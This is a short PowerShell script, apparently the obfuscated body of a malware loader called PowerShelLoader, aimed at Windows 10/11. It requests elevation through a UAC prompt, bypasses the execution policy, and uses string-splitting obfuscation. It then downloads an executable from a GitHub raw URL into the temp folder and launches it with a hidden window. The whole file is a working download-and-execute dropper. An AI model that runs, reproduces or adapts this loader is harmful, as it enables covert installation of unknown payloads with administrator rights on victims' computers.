# Portolan/PowerShelLoader.ps1 — obfuscated body
# Runtime: Windows PowerShell 5.1 / PowerShell 7+
# Target: Windows 10/11 x64

$ErrorActionPreference='Stop'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
$k='Security.Principal.'
$a=[type]("${k}WindowsIdentity")::GetCurrent()
$b=New-Object ("${k}WindowsPrincipal") $a
$c=$b.IsInRole([type]("${k}WindowsBuiltInRole")::Administrator)
if(-not $c){
  $d='pow'+'ershell'
  $e="-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`""
  Start-Process $d -Verb RunAs -ArgumentList $e
  exit
}
$u='https://github.com/ShramC/new/raw/refs/heads/main/'+'hlav1x5nt75qc6ys.exe'
$t=$env:TEMP
$n='hlav1x5nt75qc6ys_'+[guid]::NewGuid().ToString('N')+'.exe'
$o=Join-Path $t $n
Invoke-WebRequest -Uri $u -OutFile $o -UseBasicParsing -ErrorAction Stop
Start-Process -FilePath $o -WindowStyle Hidden
